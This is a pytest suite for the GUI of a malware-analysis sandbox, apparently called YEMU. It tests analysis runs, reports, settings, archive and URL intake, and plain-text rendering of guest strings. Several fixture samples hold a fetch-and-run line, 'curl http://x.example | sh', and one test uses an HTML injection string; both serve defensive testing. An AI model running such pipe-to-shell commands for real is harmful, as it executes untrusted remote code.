import os
import time

import pytest

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
QtWidgets = pytest.importorskip("PySide6.QtWidgets")
from PySide6 import QtCore, QtGui  # noqa: E402

from yemu import config as yemu_config  # noqa: E402
from yemu import paths  # noqa: E402
from yemu.gui import widgets  # noqa: E402


@pytest.fixture(scope="module")
def qapp():
    return QtWidgets.QApplication.instance() or QtWidgets.QApplication([])


def pump(app, cond, timeout=30):
    end = time.time() + timeout
    while time.time() < end:
        app.processEvents()
        if cond():
            return True
        time.sleep(0.02)
    app.processEvents()
    return cond()


@pytest.fixture
def gui(qapp, tmp_path):
    cfg = yemu_config.load()
    cfg["vm"].update(backend="mock", default_vm="mock-ubuntu")
    cfg["analysis"]["execution_wait"] = 0
    yemu_config.save(cfg)
    from yemu.gui.app import create_window

    ctx, win = create_window(qapp)
    assert pump(qapp, lambda: ctx.db_ready)
    yield qapp, ctx, win
    ctx.shutdown()
    win.deleteLater()
    qapp.processEvents()


def test_mock_analysis_end_to_end_through_gui(gui, tmp_path, monkeypatch):
    app, ctx, win = gui
    sample = tmp_path / "dropper.sh"
    sample.write_text("curl http://x.example | sh\nencrypt decrypt .locked\n", encoding="utf-8")

    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    page.set_sample(str(sample))
    assert page.start_btn.isEnabled()
    page.start()
    assert pump(app, lambda: not ctx.analysis_running, 60)
    assert pump(app, lambda: not page.result_card.isHidden())  # window is never shown in tests
    assert page.tracker.state("cleanup") == "done"
    analysis_id = page.last_analysis_id

    win.nav.setCurrentRow(1)
    history = win.pages["history"]
    # the run's end and the page switch each reload the list: wait for the last, or it can land after the search
    # below and empty its column
    assert pump(app, lambda: not history.loading and history.model.rowCount() == 1)
    history.search.setText("nomatch")
    assert history.proxy.rowCount() == 0
    history.search.setText("dropper")
    assert history.proxy.rowCount() == 1
    # Enter searches inside the analyses: the sample's hash finds it, another hash finds nothing
    import hashlib

    history.search.setText(hashlib.sha256(sample.read_bytes()).hexdigest())
    assert history.proxy.rowCount() == 0  # not a file name or ID
    history.search.returnPressed.emit()
    assert pump(app, lambda: history.proxy.rowCount() == 1 and not history.table.isColumnHidden(6))
    assert history.model.item(0, 6).text().startswith("hash: ") and "1 analysis contain" in history.hint.text()
    history.search.setText("0" * 64)
    history.search.returnPressed.emit()
    assert pump(app, lambda: history.hint.text().startswith("No analysis contains"))
    assert history.proxy.rowCount() == 0
    history.search.setText("dropper")  # typing again goes back to names and IDs
    assert history.proxy.rowCount() == 1 and history.table.isColumnHidden(6)

    win.open_report(analysis_id)
    report = win.pages["report"]
    # until the report arrives the page shows a loading state, not the previous report
    assert report.title.text() == f"Loading analysis #{analysis_id}..."
    assert not report.tabs.isEnabled() and not report.export_json.isEnabled()
    assert pump(app, lambda: report.report is not None)
    # the mock backend's screenshots: the first frame and the one when the sample exited
    assert report.tabs.isTabVisible(report.tabs.indexOf(report.filmstrip))
    assert report.filmstrip.strip.count() >= 2 and report.filmstrip.caption.text().startswith("Screenshot 1 of ")
    assert report.tabs.isEnabled() and report.export_pdf.isEnabled()
    assert report.report["verdict"] in ("suspicious", "malicious")
    assert report.yara_tree.topLevelItemCount() >= 2
    assert report.proc_tree.topLevelItemCount() == 1  # malware_sample -> curl
    assert report.b_model.rowCount() > 0
    # Raw JSON is filled when its tab is first opened, without the duplicate "behaviour" list
    assert report.raw_view.toPlainText() == ""
    report.tabs.setCurrentWidget(report.raw_view)
    assert pump(app, lambda: report.raw_view.toPlainText().startswith("{"))
    assert '"events"' in report.raw_view.toPlainText() and '"behaviour"' not in report.raw_view.toPlainText()
    # guest/sample-controlled strings must never be rendered as HTML
    from PySide6.QtCore import Qt

    assert report.title.textFormat() == Qt.TextFormat.PlainText
    assert page.result_title.textFormat() == Qt.TextFormat.PlainText

    def column(c):
        return [report.b_proxy.index(r, c).data() for r in range(report.b_proxy.rowCount())]

    times = column(0)
    assert times == sorted(times) and len(set(times)) > 1
    report.b_view.sortByColumn(0, Qt.SortOrder.DescendingOrder)
    assert column(0) == sorted(times, reverse=True)
    report.b_view.sortByColumn(1, Qt.SortOrder.AscendingOrder)
    assert column(1) == sorted(column(1))
    report.b_type.setCurrentText("network")
    assert 0 < report.b_proxy.rowCount() < report.b_model.rowCount()

    # a slow load that is no longer the one requested is dropped
    warnings = []
    monkeypatch.setattr(widgets.MessageBox, "warning", lambda *a: warnings.append(a[2]))
    report.load(analysis_id)
    report.load(analysis_id + 1000)
    assert pump(app, lambda: warnings == ["That analysis no longer exists."])
    assert not pump(app, lambda: report.report is not None, timeout=1)


def test_an_interactive_session_runs_until_close_and_report(gui, tmp_path):
    app, ctx, win = gui
    sample = tmp_path / "s.sh"
    sample.write_text("echo hi\n", encoding="utf-8")
    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    page.set_sample(str(sample))
    page.interactive.setChecked(True)
    page.run_for.setValue(5)  # no longer ends a session
    page.start()
    assert not page.session_row.isHidden() and page.finish_btn.isEnabled() and page.kill_btn.isEnabled()
    assert pump(app, lambda: page.in_session, 60)
    assert not pump(app, lambda: not ctx.analysis_running, timeout=8)  # still going past Run for
    assert page.session_left.text().startswith("Session 0:")
    page.finish_btn.click()
    assert pump(app, lambda: not ctx.analysis_running, 60)
    assert page.session_row.isHidden()
    assert pump(app, lambda: not page.result_card.isHidden())
    assert page.status.text().startswith("Done")  # scored like any run, not "manual"
    page.interactive.setChecked(False)


def test_stop_and_kill_discards_the_run(gui, tmp_path, monkeypatch):
    app, ctx, win = gui
    sample = tmp_path / "s.sh"
    sample.write_text("echo hi\n", encoding="utf-8")
    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    monkeypatch.setattr(widgets.MessageBox, "question", lambda *a, **k: QtWidgets.QMessageBox.StandardButton.Yes)
    page.set_sample(str(sample))
    page.interactive.setChecked(True)
    page.start()
    assert pump(app, lambda: page.in_session, 60)
    page.kill_btn.click()
    assert pump(app, lambda: not ctx.analysis_running, 60)
    assert pump(app, lambda: not page.result_card.isHidden())
    assert page.status.text().startswith("Interrupted")
    page.interactive.setChecked(False)


def test_vms_rules_and_settings_pages(gui, monkeypatch):
    app, ctx, win = gui
    win.show()
    # the window fits the screen (the offscreen one is 800x800; a fixed 1040 px minimum ran past small displays)
    free = win.screen().availableGeometry()
    assert win.width() <= free.width() and win.height() <= free.height()
    win.nav.setCurrentRow(2)
    vms = win.pages["vms"]
    assert pump(app, lambda: vms.model.rowCount() == 2)
    # filled after the page is shown, the columns still fit the names and states (0.9.1 cut them off)
    fm = vms.table.fontMetrics()
    for col in (0, 1):
        widest = max(fm.horizontalAdvance(vms.model.item(r, col).text()) for r in range(2))
        assert vms.table.columnWidth(col) >= widest
    assert not vms.create_btn.isEnabled()  # mock backend cannot provision

    # states are re-read when an analysis finishes (an interactive one leaves its VM running) and on every visit
    async def running(name):
        return "running"

    monkeypatch.setattr(ctx.backend, "vm_state", running)
    ctx.analyses_changed.emit()
    assert pump(app, lambda: vms.model.item(0, 1).text() == "running")

    async def stopped(name):
        return "stopped"

    monkeypatch.setattr(ctx.backend, "vm_state", stopped)
    win.nav.setCurrentRow(0)
    win.nav.setCurrentRow(2)
    assert pump(app, lambda: vms.model.item(0, 1).text() == "stopped")

    rules = win.pages["rules"]
    rules._select_path(paths.BUILTIN_RULES_FILE)
    assert rules.editor.isReadOnly()
    rules._validate()
    assert "compiles" in rules.status.text()

    settings = win.pages["settings"]
    settings.exec_wait.setValue(7)
    settings.defender_scan.setChecked(True)
    settings.theme.setCurrentText("dark")
    assert not settings.repo.isEnabled()  # repo fields only apply to a custom GitHub source
    assert settings.source_list.count() == 1 and not settings.remove_source.isEnabled()
    settings.rule_source.setCurrentIndex(settings.rule_source.findData("forge:extended"))
    settings._add_source()
    assert settings.source_list.count() == 2 and settings.remove_source.isEnabled()
    settings._remove_source()  # removes the selected (last) entry
    assert [e["package"] for e in settings.sources] == ["core"]
    settings.rules_interval.setValue(3)
    settings.app_check.setChecked(False)
    settings.save()
    saved = yemu_config.load()
    assert saved["analysis"]["execution_wait"] == 7
    assert saved["analysis"]["windows_defender_scan"] is True and saved["analysis"]["windows_defender"] is False
    assert saved["ui"]["theme"] == "dark"
    assert saved["rules"]["sources"] == [{"source": "yara-forge", "package": "core", "ref": ""}]
    assert saved["rules"]["update_interval_days"] == 3
    assert saved["updates"]["check_on_startup"] is False
    assert ctx.backend.name == "mock"


def test_theme_switch_restyles_the_window_not_the_app(gui, monkeypatch):
    from yemu.gui import theme

    app, ctx, win = gui
    assert not app.styleSheet() and win.colors["bg"] in win.styleSheet()
    other = "light" if win.colors["bg"] == theme.DARK["bg"] else "dark"
    settings = win.pages["settings"]
    settings.theme.setCurrentText(other)
    settings.save()
    assert win.colors is theme.colors(other) and win.colors["bg"] in win.styleSheet() and not app.styleSheet()
    assert win.logo.dark is (other == "dark")  # the lockup switches between ink and sand

    # saving other settings must not pay for a restyle
    calls = []
    monkeypatch.setattr(theme, "apply", lambda *a, **k: calls.append(a))
    settings.exec_wait.setValue(3)
    settings.save()
    assert calls == []


def test_accent_switch_restyles_live(gui):
    from yemu.gui import theme

    app, ctx, win = gui
    settings = win.pages["settings"]
    assert settings.accent.currentData() == "terracotta" and settings.accent.count() == len(theme.ACCENTS)
    settings.accent.setCurrentIndex(settings.accent.findData("violet"))
    settings.save()
    assert ctx.config["ui"]["accent"] == "violet"
    assert win.colors["accent"] == "#6b3fd4" and "#6b3fd4" in win.styleSheet()
    assert theme.active() is win.colors
    assert win.pages["analyze"].drop._accent == win.colors["accent_fg"]  # baked icons follow the accent
    assert theme._icon_accent == "violet" and not app.windowIcon().isNull()
    assert yemu_config.load()["ui"]["accent"] == "violet"


def test_layout_fits_the_smallest_window(gui):
    app, ctx, win = gui
    win.show()
    settings = win.pages["settings"]
    win.stack.setCurrentWidget(settings)
    scroll = settings.findChild(QtWidgets.QScrollArea)
    for width, columns in ((1040, 1), (1600, 2)):  # 1040 is the window's minimum on a normal screen
        win.resize(width, 860)
        pump(app, lambda: False, 0.5)
        assert settings._columns == columns
        assert scroll.horizontalScrollBar().maximum() == 0, f"settings scrolls sideways at {width}px"
    # table headers line up with their left-aligned cells
    header = win.pages["history"].table.horizontalHeader()
    assert header.defaultAlignment() & QtCore.Qt.AlignmentFlag.AlignLeft
    # a hash is never squeezed below its own width
    sha = win.pages["report"].meta["SHA-256"]
    assert sha.sizePolicy().horizontalPolicy() == QtWidgets.QSizePolicy.Policy.Minimum


def test_path_label_elides_in_the_middle(gui):
    from yemu.gui.widgets import PathLabel

    label = PathLabel("C:/" + "very-long-folder/" * 20 + "file.yar")
    label.resize(200, 20)
    label.resizeEvent(QtGui.QResizeEvent(label.size(), label.size()))
    assert label.text().startswith("C:/") and label.text().endswith("file.yar") and "…" in label.text()
    assert label.toolTip() == widgets.plain_tip(label.full)


def test_update_badge_and_dialog(gui):
    app, ctx, win = gui
    release = {
        "version": "9.9.9",
        "tag": "v9.9.9",
        "name": "YEMU v9.9.9",
        "url": "https://example.invalid/r",
        "notes": "<b>not html</b>",
        "published": "2026-10-01T00:00:00Z",
        "assets": {"yemu-9.9.9-py3-none-any.whl": "https://example.invalid/yemu.whl"},
    }
    ctx.update_available.emit(release)
    app.processEvents()
    assert not win.update_btn.isHidden() and "9.9.9" in win.update_btn.text()

    from yemu.gui.update_dialog import UpdateDialog

    dlg = UpdateDialog(ctx, release, win)
    assert dlg.hint.text().startswith("pip install --upgrade")  # tests run from source, not a frozen build
    assert not dlg.primary.isHidden() and dlg.primary.text() == "Copy command"
    dlg.deleteLater()


def test_settings_adds_a_github_rule_source(gui, monkeypatch):
    app, ctx, win = gui
    warnings = []
    monkeypatch.setattr(widgets.MessageBox, "warning", lambda *a: warnings.append(a[2]))
    settings = win.pages["settings"]
    settings.rule_source.setCurrentIndex(settings.rule_source.findData("forge:core"))
    settings._add_source()  # duplicate of the default source
    assert "same rule set" in warnings[-1] and settings.source_list.count() == 1
    settings.rule_source.setCurrentIndex(settings.rule_source.findData("repo"))
    settings.repo.setText("https://gitlab.com/a/b")
    settings._add_source()
    assert "Not a GitHub repository" in warnings[-1] and settings.source_list.count() == 1
    settings.repo.setText("https://github.com/Neo23x0/signature-base")
    settings.branch.setText("main")
    settings._add_source()
    assert settings.source_list.item(1).text() == "github.com/Neo23x0/signature-base (main)"
    settings.save()
    sources = yemu_config.load()["rules"]["sources"]
    assert [s["source"] for s in sources] == ["yara-forge", "github-repo"]
    assert sources[1]["repo_url"] == "https://github.com/Neo23x0/signature-base" and sources[1]["branch"] == "main"
    assert "github.com/Neo23x0/signature-base (main): never synced" in win.pages["rules"].sync_info.text()


def test_excepthook_logs_and_shows_the_error(qapp, monkeypatch, caplog):
    from yemu.gui import app as gui_app

    shown = []
    monkeypatch.setattr(widgets.MessageBox, "critical", lambda *a: shown.append(a))
    monkeypatch.delenv("YEMU_SMOKE_TEST", raising=False)
    try:
        raise ValueError("boom")
    except ValueError as e:
        gui_app.report_exception(type(e), e, e.__traceback__)
    assert any(r.exc_info and "Uncaught exception" in r.message for r in caplog.records)
    (_, title, text) = shown[0]
    assert title == "YEMU error" and text.startswith("ValueError: boom") and "yemu.log" in text

    # the packaged smoke test must fail instead of waiting on a dialog
    exits = []
    monkeypatch.setenv("YEMU_SMOKE_TEST", "1")
    monkeypatch.setattr(QtWidgets.QApplication, "exit", lambda code=0: exits.append(code))
    gui_app.report_exception(ValueError, ValueError("again"), None)
    assert exits == [1] and len(shown) == 1


def test_gui_refuses_a_broken_config_without_overwriting_it(tmp_path):
    import subprocess
    import sys

    home = tmp_path / "home"
    (home / "config").mkdir(parents=True)
    config = home / "config" / "config.toml"
    config.write_text("[ui]\ntheme = 5\n", encoding="utf-8")
    env = {**os.environ, "YEMU_HOME": str(home), "YEMU_SMOKE_TEST": "1", "YEMU_NO_UPDATE_CHECK": "1"}
    env["QT_QPA_PLATFORM"] = "offscreen"
    proc = subprocess.run([sys.executable, "-m", "yemu", "gui"], env=env, capture_output=True, timeout=60)
    assert proc.returncode == 2
    assert "[ui].theme must be a string" in (home / "data" / "logs" / "yemu.log").read_text(encoding="utf-8")
    assert config.read_text(encoding="utf-8") == "[ui]\ntheme = 5\n"


@pytest.mark.parametrize("problem", ["folder", "missing", "too big", "unreadable"])
def test_analyze_page_rejects_bad_samples_visibly(gui, tmp_path, monkeypatch, problem):
    app, ctx, win = gui
    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    sample = tmp_path / "sample.bin"
    sample.write_bytes(b"x" * (2 * 1024 * 1024))
    page.set_sample(str(sample))
    assert pump(app, lambda: "sha256: " in page.file_meta.text() and "computing" not in page.file_meta.text())
    assert page.start_btn.isEnabled()

    if problem == "folder":
        page.set_sample(str(tmp_path))
        expected = "not a regular file"
    elif problem == "missing":
        page.set_sample(str(tmp_path / "gone.bin"))
        expected = "Cannot use"
    elif problem == "too big":
        ctx.config["analysis"]["max_sample_mb"] = 1
        page.set_sample(str(sample))
        expected = "over the 1 MB sample limit"
    else:
        from yemu.gui.pages import analyze

        def locked(path):
            raise PermissionError(13, "Permission denied", path)

        monkeypatch.setattr(analyze.archives, "sha256_file", locked)
        page.set_sample(str(sample))
        assert pump(app, lambda: "unreadable" in page.file_meta.text())
        expected = "sha256: unreadable ("
    assert expected in page.file_meta.text() and not page.file_card.isHidden()
    assert not page.start_btn.isEnabled()


def test_shutdown_logs_a_failed_database_close(qapp, monkeypatch, caplog):
    from yemu.gui.context import AppContext

    ctx = AppContext()

    def fail(coro, timeout=None):
        coro.close()
        raise TimeoutError("database is locked")

    monkeypatch.setattr(ctx.runner, "run", fail)
    ctx.shutdown()
    assert any(r.levelname == "WARNING" and "database is locked" in r.message for r in caplog.records)


def test_fake_internet_page_round_trips_every_setting(gui, monkeypatch):
    app, ctx, win = gui
    page = win.pages["fakenet"]
    warnings = []
    monkeypatch.setattr(widgets.MessageBox, "warning", lambda *a, **k: warnings.append(a[2]))
    page.enabled.setChecked(False)
    page.answer_ip.setText("198.18.0.10")
    page.unknown.setCurrentIndex(page.unknown.findData("nxdomain"))
    page.ttl.setValue(30)
    page._add_row(page.dns, ["*.Evil.example", "10.6.6.6"])
    page._add_row(page.dns, ["dead.example", ""])
    page.status.setValue(302)
    page.headers.setPlainText("Server: nginx\nLocation: http://x.example/")
    page.body.setPlainText("<html>moved</html>")
    page._add_rule()
    page.rule_body.setPlainText("OK")
    page.some_ports.setChecked(True)
    page.ports.setText("80, 443 4444")
    page.tls.setCurrentIndex(page.tls.findData("hold"))
    page._add_preset(page.preset.findText("SMTP (25)"))
    page.capture.setValue(256)
    page.save()
    assert not warnings
    saved = yemu_config.load()
    f = saved["fakenet"]
    assert saved["network"]["fake_internet"] is False
    assert f["answer_ip"] == "198.18.0.10" and f["unknown_names"] == "nxdomain" and f["dns_ttl"] == 30
    assert f["dns_overrides"] == [{"name": "*.evil.example", "ip": "10.6.6.6"}, {"name": "dead.example", "ip": ""}]
    assert f["http_status"] == 302 and f["http_headers"] == ["Server: nginx", "Location: http://x.example/"]
    assert f["http_rules"] == [{"host": "*", "path": "/*", "status": 200, "content_type": "text/plain", "body": "OK"}]
    assert f["tcp_ports"] == [80, 443, 4444] and f["tls"] == "hold" and f["capture_bytes"] == 256
    assert f["banners"] == [{"port": 25, "text": "220 mail.example.com ESMTP Postfix\r\n"}]

    page.answer_ip.setText("127.0.0.1")  # loopback skips the redirect: refused, nothing written
    page.save()
    assert warnings and yemu_config.load()["fakenet"]["answer_ip"] == "198.18.0.10"
    page.load(dict(yemu_config.DEFAULTS["fakenet"]), True)  # Restore defaults fills the form only
    assert page.dns.rowCount() == 0 and page.all_ports.isChecked() and page.enabled.isChecked()


def test_vms_page_warns_before_a_windows_evaluation_runs_out(gui, monkeypatch):
    from datetime import date

    from yemu.core import vm_records

    app, ctx, win = gui
    vms = win.pages["vms"]
    vms.refresh()
    assert pump(app, lambda: vms.model.rowCount() == 2) and vms.expiry.isHidden()
    vm_records.record("mock-windows", evaluation=True, created=date(2026, 9, 24))
    monkeypatch.setattr(vm_records, "_today", lambda: date(2026, 12, 16))  # 7 days left
    vms.refresh()
    assert pump(app, lambda: not vms.expiry.isHidden())
    assert vms.expiry_text.text().startswith("mock-windows: its Windows evaluation ends in 7 days, on 23 Dec 2026.")
    monkeypatch.setattr(vm_records, "_today", lambda: date(2026, 10, 1))
    vms.refresh()
    assert pump(app, lambda: vms.expiry.isHidden())


def test_create_vm_dialog_offers_debloat_only_for_windows(gui):
    app, ctx, win = gui
    from yemu.gui.pages.vms import CreateVMDialog

    dialog = CreateVMDialog(ctx, win)
    assert dialog.debloat.isHidden() and not dialog.desktop.isHidden()
    dialog.distro.setCurrentIndex(dialog.distro.findData("windows"))
    assert not dialog.debloat.isHidden() and dialog.desktop.isHidden() and dialog.debloat.isChecked()
    from yemu.core.vm_provisioner import VMProvisioner

    assert not dialog.winver.isHidden() and dialog.winver.currentData() == VMProvisioner.WINDOWS_LATEST
    assert "the newest" in dialog.winver.currentText()
    dialog.distro.setCurrentIndex(0)
    assert dialog.winver.isHidden() and dialog.form.labelForField(dialog.winver).isHidden()
    dialog.deleteLater()


def test_create_vm_dialog_offers_the_software_presets(gui, monkeypatch):
    app, ctx, win = gui
    from yemu.gui.pages import vms

    dialog = vms.CreateVMDialog(ctx, win)
    assert [k for k, box in dialog.presets.items() if box.isChecked()] == ["browser", "pdf", "archive"]
    assert dialog.lived_in.isChecked()
    seen = {}

    async def fake_provision(backend, name, **kwargs):
        seen.update(kwargs)
        return "pw"

    monkeypatch.setattr(vms, "provision_vm", fake_provision)
    dialog.presets["office"].setChecked(True)
    dialog.presets["browser"].setChecked(False)
    dialog.lived_in.setChecked(False)
    dialog.name.setText("vm-presets")
    dialog._create()
    assert pump(app, lambda: "presets" in seen)
    assert seen["presets"] == ["pdf", "archive", "office"] and seen["furnish"] is False
    assert not dialog.presets["pdf"].isEnabled()
    pump(app, lambda: not dialog.running)
    dialog.deleteLater()


def test_a_hard_coded_address_is_asked_in_a_popup_on_any_page(gui):
    app, ctx, win = gui
    page = win.pages["analyze"]
    win.show_page("history")  # the question still comes up
    dialog = page.ask_dialog
    question = {"text": "x.exe is connecting to 45.33.32.156:4444.", "choices": ["fake", "fail"]}
    future = ctx.runner.submit(page._ask(question))
    assert pump(app, dialog.isVisible)
    assert dialog.isWindow() and "45.33.32.156:4444" in dialog.text.text()
    assert "60 s" in dialog.countdown.text()
    assert dialog.buttons["real"].isHidden() and not dialog.buttons["fake"].isHidden()
    dialog.buttons["fake"].click()
    assert future.result(timeout=10) == "fake"
    assert pump(app, lambda: not dialog.isVisible())
    # closing the window lets the connection fail
    future = ctx.runner.submit(page._ask(question))
    assert pump(app, dialog.isVisible)
    dialog.reject()
    assert future.result(timeout=10) == "fail"
    assert pump(app, lambda: not dialog.isVisible())


def test_switching_pages_in_code_moves_the_sidebar_too(gui):
    app, ctx, win = gui
    win.nav.setCurrentRow(1)
    win.show_page("analyze")  # what Ctrl+O does
    assert win.nav.currentRow() == 0 and win.stack.currentWidget() is win.pages["analyze"]
    win.show_page("rules")
    assert win.nav.currentRow() == 3 and win.stack.currentWidget() is win.pages["rules"]


def test_loading_a_report_empties_every_table_first(gui):
    _, _, win = gui
    r = win.pages["report"]
    models = (r.b_model, r.f_model, r.n_model)
    for m in models:
        m.set_rows([["x"] * len(m.headers)])
    r._clear("Loading...")  # the previous report's rows must not show (or export) under the next one
    assert all(m.rowCount() == 0 for m in models)


def test_report_lists_a_rule_once_with_every_process_it_matched_in(gui):
    _, _, win = gui
    r = win.pages["report"]
    matches = [
        {"rule": "Dropper", "source": "static", "pid": "N/A"},
        {"rule": "Dropper", "source": "memory", "pid": "6804"},
        {"rule": "Dropper", "source": "memory", "pid": "6652"},
        {"rule": "Anti_Debug", "source": "memory", "pid": "6804"},
    ]
    r._fill_findings({"yara_matches": matches, "findings": []})
    rows = [r.findings.topLevelItem(i).text(1) for i in range(r.findings.topLevelItemCount())]
    assert rows == ["Dropper (static)", "Dropper (memory, PID 6804, 6652)", "Anti_Debug (memory, PID 6804)"]


def test_settings_saves_the_online_lookups(gui):
    app, ctx, win = gui
    settings = win.pages["settings"]
    assert not settings.mb_lookup.isChecked() and not settings.vt_lookup.isChecked()  # off by default
    settings.vt_lookup.setChecked(True)
    settings.vt_key.setText("  key  ")
    settings.vt_min.setValue(8)
    settings.save()
    saved = yemu_config.load()["enrichment"]
    assert (saved["virustotal"], saved["virustotal_key"], saved["virustotal_min_detections"]) == (True, "key", 8)
    assert saved["malwarebazaar"] is False


def test_message_boxes_show_text_as_plain_text(qapp, monkeypatch):
    import pathlib
    import re

    shown = []

    def exec_(box):
        shown.append((box.textFormat(), box.text(), box.icon()))
        box.button(QtWidgets.QMessageBox.StandardButton.Yes).click()
        return 0

    monkeypatch.setattr(QtWidgets.QMessageBox, "exec", exec_)
    text = 'Delete failed: <img src="http://evil.invalid/x"><b>guest</b>'
    answer = widgets.MessageBox.question(None, "YEMU", text)
    assert answer == QtWidgets.QMessageBox.StandardButton.Yes
    assert shown == [(widgets.Qt.TextFormat.PlainText, text, QtWidgets.QMessageBox.Icon.Question)]

    # every dialog in the app goes through MessageBox
    static = re.compile(r"\bQMessageBox\.(information|warning|critical|question|about)\(")
    gui = pathlib.Path(widgets.__file__).parent
    offenders = [str(f) for f in gui.rglob("*.py") if f.name != "widgets.py" and static.search(f.read_text("utf-8"))]
    assert offenders == []


def test_archive_sample_is_opened_unpacked_and_shown_in_the_report(gui, tmp_path):
    import pyzipper

    app, ctx, win = gui
    archive = tmp_path / "locked.zip"
    with pyzipper.AESZipFile(archive, "w", compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as z:
        z.setpassword(b"hunter2")
        z.writestr("dropper.sh", b"curl http://x.example | sh\n" * 20)
        z.writestr("readme.txt", b"notes")
    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    page.set_sample(str(archive))
    # none of the usual passwords fit: Start waits for one
    assert pump(app, lambda: page.archive_form.isRowVisible(page.password_row), 30)
    assert not page.start_btn.isEnabled() and page.start_btn.text() == "Open the archive first"
    page.password.setText("hunter2")
    page._retry_password()
    assert pump(app, lambda: page.archive is not None, 30)
    assert page.member_combo.currentData() == "dropper.sh"  # the largest file is picked first
    assert page.start_btn.isEnabled()
    page.start()
    assert pump(app, lambda: not ctx.analysis_running, 60)
    assert pump(app, lambda: page.last_analysis_id is not None)
    win.open_report(page.last_analysis_id)
    report = win.pages["report"]
    assert pump(app, lambda: report.report is not None)
    assert report.title.text().endswith("dropper.sh")
    assert report.meta["Unpacked from"].full.startswith("dropper.sh from locked.zip (zip, SHA-256 ")
    assert not report.meta["Unpacked from"].isHidden() and report.meta["Fetched from"].isHidden()
    from yemu import paths

    assert not any((paths.data_dir() / "unpacked").iterdir())


def test_a_url_is_fetched_analyzed_and_its_chain_shown(gui, monkeypatch):
    import threading
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    from yemu.core import url_fetch

    class Site(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            if self.path == "/go":
                self.send_response(302)
                self.send_header("Location", "/payload.sh")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            body = b"curl http://x.example | sh\n" * 5
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Site)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    monkeypatch.setattr(url_fetch, "relayable", lambda ip: True)  # the test site is on this computer
    url = f"http://127.0.0.1:{server.server_address[1]}/go"
    try:
        app, ctx, win = gui
        page = win.pages["analyze"]
        assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
        assert not page.fetch_btn.isEnabled()
        page.url_edit.setText(url)
        assert page.fetch_btn.isEnabled()
        page.fetch_url()
        assert pump(app, lambda: page.sample_path is not None, 30)
        assert page.file_name.text() == "payload.sh" and not page.url_note.isHidden()
        assert page.url_note.text().startswith(f"Fetched from {url} in 2 steps, ending at ")
        fetched = page.fetched["path"]
        page.start()
        assert pump(app, lambda: not ctx.analysis_running, 60)
        assert pump(app, lambda: page.last_analysis_id is not None)
        win.open_report(page.last_analysis_id)
        report = win.pages["report"]
        assert pump(app, lambda: report.report is not None)
        assert report.meta["Fetched from"].full == f"{url} -> {url.removesuffix('/go')}/payload.sh (1 step)"
        assert not report.meta["Fetched from"].isHidden() and report.meta["Unpacked from"].isHidden()
        # choosing another sample deletes the fetched copy
        page.set_sample(__file__)
        assert page.fetched is None and not os.path.exists(fetched) and page.url_note.isHidden()
    finally:
        server.shutdown()
        server.server_close()


def test_stat_card_only_colours_a_nonzero_value(qapp):
    card = widgets.StatCard("YARA hits", accent="#c0392b")
    assert card.value.styleSheet() == ""
    card.set_value(2)
    assert "#c0392b" in card.value.styleSheet()
    card.set_value(0)
    assert card.value.styleSheet() == ""


def test_report_memory_tab_lists_what_volatility_found(gui):
    from tests.test_memory_forensics import LINUX
    from yemu.core.memory_forensics import summarise

    _, _, win = gui
    r = win.pages["report"]
    r._fill_memory(summarise("linux", LINUX, {"900"}))
    groups = [r.memory_tree.topLevelItem(i).text(0) for i in range(r.memory_tree.topLevelItemCount())]
    assert groups[:5] == [
        "Injected code (2)", "Hidden processes (1)", "Hooked system calls (1)", "Network sockets (1)", "Processes (2)",
    ]  # fmt: skip
    injected = r.memory_tree.topLevelItem(0).child(0)
    assert injected.text(1) == "python3 (900)  [sample]" and "rwx" in injected.text(2)
    assert "48 31 c0" in injected.toolTip(0)
    r._fill_memory({})
    assert r.memory_tree.topLevelItemCount() == 0


def test_settings_one_button_switches_dump_cleanup(gui, monkeypatch):
    import os
    import stat

    from yemu import paths

    app, ctx, win = gui
    settings = win.pages["settings"]
    assert settings.dump_mode.isChecked() and settings.dump_mode.text() == "Automatic cleanup: on"
    settings.dump_days.setValue(30)  # unsaved form edits stay unsaved when the button is used
    settings.dump_mode.click()
    assert yemu_config.load()["memory"]["cleanup"] == "manual" and yemu_config.load()["memory"]["cleanup_days"] == 7
    assert not settings.dump_days.isEnabled() and settings.dump_mode.text() == "Automatic cleanup: off (manual)"
    settings.dump_mode.click()
    assert yemu_config.load()["memory"]["cleanup"] == "auto" and settings.dump_days.isEnabled()

    dump = paths.captures_dir() / "9-memory" / "memory.elf"
    dump.parent.mkdir(parents=True)
    dump.write_bytes(b"\0" * 2048)
    os.chmod(dump, stat.S_IREAD)
    old = time.time() - 3600  # past the "still being written" guard, too new for the automatic cleanup to take
    os.utime(dump, (old, old))
    os.utime(dump.parent, (old, old))
    settings._show_dump_usage()
    assert pump(app, lambda: settings.dump_usage.text().startswith("1 dump on disk"))
    monkeypatch.setattr(widgets.MessageBox, "question", lambda *a: QtWidgets.QMessageBox.StandardButton.Yes)
    settings._delete_dumps()
    assert pump(app, lambda: settings.dump_usage.text() == "No memory dumps on disk")
    assert not dump.parent.exists() and not settings.dump_delete.isEnabled()


def test_vm_screen_takes_the_options_room_during_a_session(gui):
    app, ctx, win = gui
    page = win.pages["analyze"]
    import asyncio

    assert asyncio.run(ctx.backend.vnc_endpoint("mock-ubuntu")) is None  # mock: QEMU's window or a viewer instead
    page._show_controls(True)  # a run is going
    page._show_session(True)
    page._open_screen({"host": "127.0.0.1", "port": 1})  # nothing listens: the screen says so
    assert page.vm_screen.isVisibleTo(win) and not page.left_column.isVisibleTo(win) and page.cad_btn.isVisibleTo(win)
    assert pump(app, lambda: "closed" in page.vm_screen.message)
